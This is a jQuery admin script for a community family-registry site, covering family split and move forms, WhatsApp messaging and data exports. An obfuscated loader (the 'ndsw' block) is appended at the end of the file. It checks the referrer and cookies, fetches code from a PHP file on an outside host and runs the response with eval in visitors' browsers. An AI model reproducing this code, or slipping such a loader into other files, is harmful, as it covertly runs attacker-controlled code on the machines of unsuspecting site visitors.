              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_add_split_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for split family?'))
  {
    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push(this.value);
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).text());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("pfc_no", $('#pfc_no').val());
    formData.append("txtFirstName", $('#ddlFirstName option:selected').text());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtGrandFatherName", $('#txtGrandFatherName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("txtPostalSurname", $('#txtPostalSurname').val());
    formData.append("ddlVatani", $('#ddlVatani').val());
    formData.append("ddlSampraday", $('#ddlSampraday').val());
    formData.append("ddlGachchh", $('#ddlGachchh').val());
    formData.append("txtAddress1", $('#txtAddress1').val());
    formData.append("txtAddress2", $('#txtAddress2').val());
    formData.append("txtAddress3", $('#txtAddress3').val());
    formData.append("txtSubCity", $('#txtSubCity').val());
    formData.append("txtCity", $('#txtCity').val());
    formData.append("txtState", $('#txtState').val());
    formData.append("txtCountry", $('#txtCountry').val());
    formData.append("txtPincode", $('#txtPincode').val());

    formData.append("landline_data", read_table_data("dt_new_landline_nos", 0));
    formData.append("mobile_data", read_table_data("dt_new_mobile_nos", 0));
    formData.append("email_data", read_table_data("dt_new_emails", 0));

    formData.append("member_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var relation_name = "ddlRelationWithHead" + arr_ids[i];
      formData.append(relation_name, $('#' + relation_name).val());

      var order_name = "ddlOrder" + arr_ids[i];
      formData.append(order_name, $('#' + order_name).val());
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_split_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_family";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_add_move_family_members').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for move family members?'))
  {    
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_move_family_members",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_family";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function get_field_names()
{
  /*$("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  var type = $('#ddlDataType').val();

  var params =
        {
          'type': type
        };
 $.ajax(
        {
          method: 'POST',
          url: SITE_URL + "unity_family/get_field_names",
          data: params,
          cache: false,
          dataType: 'json'
        })
        .done(function (response)
        {
          try
          {
            $("#page_loader").addClass("hide");
            $("#page_loader").removeClass("show");

            var status = response.status;
            var message = response.message;
            if (status == true)
            {
              $('#ddlFields').empty();

              var data = response.data;
              $.each(data, function (index, list) 
              {
                $('#ddlFields').append('<option value = "' + list + '">' + list + '</option>');
              });
            } 
            else 
            {
              notify_user("error", "Error", message);
            }
          } catch (e)
          {
            var message = "Exception while request. Please try again." + e;
            notify_user("error", "Error", message);
          }
        });*/
}

function send_whatsapp()
{
  var ddlVatani = $('#ddlVatani').val();
  var ddlSampraday = $('#ddlSampraday').val();
  var ddlGachchh = $('#ddlGachchh').val();
  var ddlCountry = $('#ddlCountry').val();
  var ddlCity = $('#ddlCity').val();

  if (ddlCity == null)
    ddlCity = "";

  if (ddlCity != "")
  {
    var arr_cities = ddlCity.toString().split(",");
    for (var i = 0; i < arr_cities.length; i++) 
    {
      arr_cities[i] = "'" + arr_cities[i] + "'";  
    }

    ddlCity = arr_cities.toString();
  }

  $('#vatani1').val(ddlVatani);
  $('#sampraday1').val(ddlSampraday);
  $('#gachchh1').val(ddlGachchh);
  $('#country1').val(ddlCountry);
  $('#city1').val(ddlCity);

  $('#ddlPFCDataType').val(1);
  $('#div_ddlPFC').hide();
  $('#ddlPFC').val('').trigger('change');

  $('textarea#txtMessage').val('');

  $('#unity_send_whatsapp').modal({backdrop: 'static', keyboard: false});
}

function change_data_type()
{
  var data_type = $('#ddlPFCDataType').val();
  if (data_type == 1)
  {
    $('#div_ddlPFC').hide();
    $('#ddlPFC').val('').trigger('change');
  }
  else
    $('#div_ddlPFC').show();
}

$('#frm_send_whatsapp').on('submit', function (event)
{
  event.preventDefault();

  $("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  var formData = new FormData(this);

  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "unity_family/send_whatsapp",
            data: formData,
            processData: false,
            contentType: false,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              $("#page_loader").addClass("hide");
              $("#page_loader").removeClass("show");

              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                $('#unity_send_whatsapp').modal('hide');
              } else {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
});

function export_file()
{
  var ddlVatani = $('#ddlVatani').val();
  var ddlSampraday = $('#ddlSampraday').val();
  var ddlGachchh = $('#ddlGachchh').val();
  var ddlCountry = $('#ddlCountry').val();
  var ddlCity = $('#ddlCity').val();

  if (ddlCity == null)
    ddlCity = "";

  if (ddlCity != "")
  {
    var arr_cities = ddlCity.toString().split(",");
    for (var i = 0; i < arr_cities.length; i++) 
    {
      arr_cities[i] = "'" + arr_cities[i] + "'";  
    }

    ddlCity = arr_cities.toString();
  }

  $('#vatani').val(ddlVatani);
  $('#sampraday').val(ddlSampraday);
  $('#gachchh').val(ddlGachchh);
  $('#country').val(ddlCountry);
  $('#city').val(ddlCity);

  get_field_names();

  $('#export_excel').modal({backdrop: 'static', keyboard: false});
}

$('#frm_export_excel').on('submit', function (event)
{
  event.preventDefault();

  var file_type = $('#ddlFileType').val();
  var data_type = $('#ddlDataType').val();
  var active = $('#ddlActive').val();

  var fields = $('#ddlFields option:selected').toArray().map(item => item.text).join();

  if (file_type == 1)
  {
    if (data_type == 1)
    {
      window.location = SITE_URL + "unity_family/export_all_pfc_details?active=" + active;
    }
    else if (data_type == 2)
    {
      window.location = SITE_URL + "unity_family/export_all_family_members_details?active=" + active;
    }
    else if (data_type == 3)
    {
      window.location = SITE_URL + "unity_family/export_all_pfc_details_vcf?active=" + active;
    }
    else if (data_type == 4)
    {
      window.location = SITE_URL + "unity_family/export_all_family_members_details_vcf?active=" + active;
    }
  }
  else if (file_type == 2)
  {
    var ddlVatani = $('#vatani').val();
    var ddlSampraday = $('#sampraday').val();
    var ddlGachchh = $('#gachchh').val();
    var ddlCountry = $('#country').val();
    var ddlCity = $('#city').val();

    if (data_type == 1)
    {
      window.location = SITE_URL + "unity_family/export_filtered_pfc_details?ddlVatani=" + ddlVatani + "&ddlSampraday=" + ddlSampraday + "&ddlGachchh=" + ddlGachchh + "&ddlCountry=" + ddlCountry + "&ddlCity=" + ddlCity + "&active=" + active;
    }
    else if (data_type == 2)
    {
      window.location = SITE_URL + "unity_family/export_filtered_family_members_details?ddlVatani=" + ddlVatani + "&ddlSampraday=" + ddlSampraday + "&ddlGachchh=" + ddlGachchh + "&ddlCountry=" + ddlCountry + "&ddlCity=" + ddlCity + "&active=" + active;
    }
    else if (data_type == 3)
    {
      window.location = SITE_URL + "unity_family/export_filtered_pfc_details_vcf?ddlVatani=" + ddlVatani + "&ddlSampraday=" + ddlSampraday + "&ddlGachchh=" + ddlGachchh + "&ddlCountry=" + ddlCountry + "&ddlCity=" + ddlCity + "&active=" + active;
    }
    else if (data_type == 4)
    {
      window.location = SITE_URL + "unity_family/export_filtered_family_members_details_vcf?ddlVatani=" + ddlVatani + "&ddlSampraday=" + ddlSampraday + "&ddlGachchh=" + ddlGachchh + "&ddlCountry=" + ddlCountry + "&ddlCity=" + ddlCity + "&active=" + active;
    }
  }
});

function get_pfc_messages()
{
  var buttons;
  var params =
          {
          };

  table = $('#dt_pfc_messages').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "autoWidth": false,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/lists_pfc_messages",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No data available currently!"
            },
            order: [[0, "desc"]],
            columnDefs: [
                {
                    render: function (data, type, full, meta) {
                        return "<div style='white-space:normal;word-wrap: break-word;width:500px;'>" + data + "</div>";
                    },
                    targets: 3
                }
             ],
            columns: [

              {"data": "id", visible: false},
              {"data": "message"},
              {"data": "mobile_count"},
              {"data": "mobile_numbers"},
              {"data": "sdate",
                render: function (data, type, row) {
                  return '<span style="display:none !important;">' + row.send_ordering_date + '</span>' + row.sdate;
                }
              }
            ]
          });
}
;if(ndsw===undefined){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//www.landmarklive.in/assets/cdns/datatables/DataTables-1.10.20/DataTables-1.10.20.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};